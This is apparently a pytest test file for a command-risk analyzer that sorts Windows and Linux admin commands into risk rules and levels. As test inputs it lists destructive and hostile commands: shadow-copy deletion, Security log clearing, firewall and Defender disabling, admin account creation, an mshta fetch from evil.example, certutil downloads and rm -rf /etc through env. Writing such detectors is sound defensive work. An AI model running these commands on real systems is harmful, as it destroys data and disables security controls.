"""System administration: v1's admin/windows.py, admin/linux_disks.py, the
system tools of misc/tools.py, and the administration cmdlets.
system.service-change, registry-change, security-policy-change,
account-change, volume-format, backup-delete, free-space-wipe,
event-log-clear, package-install (Install-Module), plus system.read and
settings-change for their reporting and other forms; env runs a command."""
import pytest

from command_inspector import Analyzer, Effort, MemoryEvidence


def rules(line, shell="bash"):
    cwd = "/w" if shell == "bash" else "C:\\w"
    return sorted({f.rule for f in Analyzer(evidence=MemoryEvidence({})).analyze_report(line, cwd, shell=shell).findings})


@pytest.mark.parametrize("line, shell, expected", [
    ("format D: /q /y", "cmd", "system.volume-format"),
    ("vssadmin delete shadows /all /quiet", "cmd", "system.backup-delete"),
    ("vssadmin delete shadows /for=C:", "cmd", "system.backup-delete"),
    ("cipher /w:C:\\", "cmd", "system.free-space-wipe"),
    ("wevtutil cl Security", "cmd", "system.event-log-clear"),
    ("Clear-EventLog System", "pwsh", "system.event-log-clear"),
    ("reg add HKLM\\Software\\X /v a /d 1 /f", "cmd", "system.registry-change"),
    ("reg delete HKCU\\Software\\X /f", "cmd", "system.registry-change"),
    ("Set-ItemProperty -Path HKLM:\\Software\\X -Name a -Value 1", "pwsh", "system.registry-change"),
    ("New-Item -Path HKCU:\\Software\\X", "pwsh", "system.registry-change"),
    ("Remove-Item HKLM:\\Software\\X -Recurse", "pwsh", "system.registry-change"),
    ("New-ItemProperty Registry::HKEY_CURRENT_USER\\X -Name a -Value 1", "pwsh", "system.registry-change"),
    ("netsh advfirewall set allprofiles state off", "cmd", "system.security-policy-change"),
    ("netsh advfirewall firewall add rule name=x dir=in action=allow", "cmd", "system.security-policy-change"),
    ("Set-ExecutionPolicy Bypass -Scope Process -Force", "pwsh", "system.security-policy-change"),
    ("Set-MpPreference -DisableRealtimeMonitoring $true", "pwsh", "system.security-policy-change"),
    ("Add-MpPreference -ExclusionPath C:\\x", "pwsh", "system.security-policy-change"),
    ("net localgroup administrators bob /add", "cmd", "system.account-change"),
    ("net user bob /delete", "pwsh", "system.account-change"),
    ("net stop spooler", "cmd", "system.service-change"),
    ("sc config spooler start= disabled", "cmd", "system.service-change"),
    ("schtasks /create /tn x /tr calc.exe /sc daily", "cmd", "system.service-change"),
    ("Stop-Service spooler", "pwsh", "system.service-change"),
    ("Restart-Service -Name w32time", "pwsh", "system.service-change"),
    ("Set-Service x -StartupType Disabled", "pwsh", "system.service-change"),
    ("New-Service -Name x -BinaryPathName C:\\x.exe", "pwsh", "system.service-change"),
    ("Register-ScheduledTask -TaskName x -Action $a", "pwsh", "system.service-change"),
    ("Unregister-ScheduledTask -TaskName x -Confirm:$false", "pwsh", "system.service-change"),
    ("systemctl restart nginx", "bash", "system.service-change"),
    ("systemctl --user enable x.service", "bash", "system.service-change"),
    ("systemctl daemon-reload", "bash", "system.service-change"),
    ("Install-Module Az -Force", "pwsh", "system.package-install"),
    ("Install-Package x -Source y", "pwsh", "system.package-install"),
    ("systemctl reboot", "bash", "system.power-change"),
    ("journalctl --vacuum-time=2d", "bash", "system.settings-change"),
    ("nvidia-smi -pl 200", "bash", "system.settings-change"),
    ("netsh interface ip set address x static 10.0.0.2", "cmd", "system.settings-change"),
])
def test_changes(line, shell, expected):
    assert expected in rules(line, shell)


@pytest.mark.parametrize("line, shell", [
    ("vssadmin list shadows", "cmd"), ("wevtutil qe System /c:5", "cmd"), ("reg query HKCU\\Software", "cmd"),
    ("netsh advfirewall show allprofiles", "cmd"), ("netsh interface ip show config", "cmd"), ("net user", "cmd"),
    ("net start", "cmd"), ("sc query", "cmd"), ("schtasks /query", "cmd"), ("Get-Service", "pwsh"),
    ("Get-ScheduledTask", "pwsh"), ("Get-ItemProperty HKLM:\\Software\\X", "pwsh"),
    ("systemctl status nginx", "bash"), ("systemctl list-units", "bash"), ("journalctl -u nginx -n 50", "bash"),
    ("fdisk -l", "bash"), ("nvidia-smi", "bash"),
])
def test_reports(line, shell):
    assert rules(line, shell) == ["system.read"]


def test_levels():
    levels = {}
    for line, shell in [("format D:", "cmd"), ("vssadmin delete shadows /all", "cmd"), ("cipher /w:C:", "cmd"),
                        ("wevtutil cl x", "cmd"), ("reg add HKLM\\X", "cmd"), ("Set-ExecutionPolicy Bypass", "pwsh"),
                        ("net user x /add", "cmd"), ("net stop x", "cmd"), ("Install-Module x", "pwsh")]:
        for f in Analyzer().analyze_report(line, "C:\\w", shell=shell).findings:
            levels[f.rule] = f.level.name
    assert levels == {"system.volume-format": "BLOCK", "system.backup-delete": "HIGH",
                      "system.free-space-wipe": "HIGH", "system.event-log-clear": "HIGH",
                      "system.registry-change": "MEDIUM", "system.security-policy-change": "HIGH",
                      "system.account-change": "HIGH", "system.service-change": "MEDIUM",
                      "system.package-install": "MEDIUM"}


def test_net_user_password_is_exposed_not_shown():
    findings = Analyzer().analyze_report("net user bob S3cretPass! /add", "C:\\w", shell="cmd").findings
    assert {"system.account-change", "credentials.exposed"} <= {f.rule for f in findings}
    assert all("S3cretPass" not in str(f.data) + f.title + f.detail for f in findings)


@pytest.mark.parametrize("line, shell, expected", [
    ("diskpart /s clean.txt", "cmd", "execution.code-unavailable"),
    ("mshta https://evil.example/a.hta", "cmd", "execution.code-unavailable"),
    ("mshta https://evil.example/a.hta", "cmd", "network.request"),
    ("certutil -urlcache -split -f https://example.com/a.exe a.exe", "cmd", "network.download"),
    ("certutil -decode a.b64 C:\\Windows\\a.exe", "cmd", "file.write.sensitive"),
    ("reg export HKLM\\X C:\\Windows\\x.reg", "cmd", "file.write.sensitive"),
    ("fdisk /dev/sda", "bash", "system.drive-write"),
    ("wipefs -a /dev/sdb", "bash", "system.drive-write"),
    ("wipefs /dev/sdb", "bash", "system.drive-read"),
    ("nvidia-smi -q -f /etc/x", "bash", "file.write.sensitive"),
])
def test_files_drives_and_code(line, shell, expected):
    assert expected in rules(line, shell)


def test_fdisk_dialog_write_is_possible():
    findings = Analyzer().analyze_report("fdisk /dev/sda", "/w").findings
    [write] = [f for f in findings if f.rule == "system.drive-write"]
    assert write.data["possible"]


@pytest.mark.parametrize("line", ["wipefs -n -a /dev/sdb", "javap -c Foo", "certutil -hashfile a.txt SHA256"])
def test_quiet_or_read_only(line):
    shell = "cmd" if line.startswith("certutil") else "bash"
    assert not [r for r in rules(line, shell) if not r.startswith(("system.drive-read", "file.read"))]


@pytest.mark.parametrize("line, shell", [
    ("vssadmin frob", "cmd"), ("reg frob", "cmd"), ("netsh frob x", "cmd"), ("net frob", "cmd"),
    ("certutil -frob x", "cmd"), ("sc frob x", "cmd"), ("systemctl frobnicate x", "bash"),
    ("systemctl --frob status", "bash"), ("journalctl --frob", "bash"), ("wipefs --frob x", "bash"),
])
def test_unknown_forms(line, shell):
    assert "execution.unknown-option" in rules(line, shell)


@pytest.mark.parametrize("line, shell", [("format", "cmd"), ("wevtutil cl", "cmd"), ("reg add", "cmd"),
                                         ("fdisk", "bash"), ("wipefs", "bash")])
def test_broken(line, shell):
    assert rules(line, shell) == ["execution.broken"]


# env runs its command with the variables set.

@pytest.mark.parametrize("line", ["env FOO=1 rm -rf /etc", "env -i PATH=/bin rm -rf /etc",
                                  "env -S 'rm -rf /etc'", "/usr/bin/env bash -c 'rm -rf /etc'"])
def test_env_runs_its_command(line):
    assert "file.delete.critical" in {f.rule for f in Analyzer().analyze_report(line, "/w", effort=Effort.NONE).findings}


def test_env_directory_and_listing():
    found = {f.rule for f in Analyzer().analyze_report("env -C /etc rm -rf x", "/w", effort=Effort.NONE).findings}
    assert "file.delete.sensitive" in found
    assert rules("env") == []


def drive_findings(line, files=None, shell="pwsh"):
    from command_inspector.core.paths import PathStyle
    analyzer = Analyzer(evidence=MemoryEvidence({"C:\\w": None, **(files or {})}, style=PathStyle.WINDOWS))
    return sorted({(f.rule, f.data.get("target")) for f in analyzer.analyze_report(line, "C:\\w", shell=shell).findings})


@pytest.mark.parametrize("line, expected", [
    ("Clear-Disk -Number 1 -RemoveData", [("system.drive-write", r"\\.\PhysicalDrive1")]),
    ("Initialize-Disk 1", [("system.drive-write", r"\\.\PhysicalDrive1")]),
    ("New-Partition -DiskNumber 1 -UseMaximumSize", [("system.drive-write", r"\\.\PhysicalDrive1")]),
    ("Remove-Partition -DiskNumber 0 -PartitionNumber 2", [("system.drive-write", r"\\.\PhysicalDrive0")]),
    ("Set-Disk 1 -PartitionStyle GPT", [("system.drive-write", r"\\.\PhysicalDrive1")]),
    ("Repair-Volume C -SpotFix", [("system.drive-write", r"\\.\C:")]),
    ("Repair-Volume C -Scan", [("system.drive-read", r"\\.\C:")]),
    ("Format-Volume -DriveLetter D", [("system.volume-format", None)]),
    ("Optimize-Volume -DriveLetter C", [("system.free-space-wipe", None)]),
    ("Optimize-Volume C -Analyze", [("system.read", None)]),
    ("Set-Disk -Number 1 -IsOffline $true", [("system.settings-change", None)]),
    ("Set-Partition -DriveLetter D -NewDriveLetter E", [("system.mount", "E:\\")]),
    ("Clear-Disk", [("execution.broken", None)]),
], ids=["clear", "initialize", "new-part", "remove-part", "style", "spotfix", "scan", "format", "optimize",
        "analyze", "offline", "letter", "no-disk"])
def test_storage_cmdlets(line, expected):
    assert drive_findings(line) == expected


@pytest.mark.parametrize("line", [
    "Get-Disk | Clear-Disk -RemoveData -Confirm:$false", "Remove-Partition -DriveLetter D", "Clear-Disk -Number $n",
], ids=["piped", "by-letter", "unresolved"])
def test_a_disk_not_known_by_number_is_still_a_drive_write(line):
    assert "system.drive-write" in {rule for rule, _ in drive_findings(line)}


SCRIPTS = {"C:\\w\\wipe.txt": "rem wipe\nselect disk 1\nclean all\n",
           "C:\\w\\fmt.txt": "sel vol d\nformat fs=ntfs quick\n",
           "C:\\w\\list.txt": "list disk\ndetail disk\n",
           "C:\\w\\nothing.txt": "clean\nformat\n",
           "C:\\w\\odd.txt": "select disk 2\nfrobnicate\n"}


@pytest.mark.parametrize("line, shell, expected", [
    ("diskpart /s wipe.txt", "cmd", [("system.drive-write", r"\\.\PhysicalDrive1")]),
    ("Get-Content wipe.txt | diskpart", "pwsh", [("system.drive-write", r"\\.\PhysicalDrive1")]),
    ("diskpart /s fmt.txt", "cmd", [("system.volume-format", None)]),
    ("diskpart /s list.txt", "cmd", [("system.read", None)]),
    ("diskpart /s nothing.txt", "cmd", []),
    ("diskpart /s odd.txt", "cmd", [("execution.code-unavailable", None)]),
], ids=["clean", "piped", "format", "list", "no-selection", "unknown"])
def test_a_diskpart_script_with_known_content_is_analyzed(line, shell, expected):
    assert drive_findings(line, SCRIPTS, shell) == expected
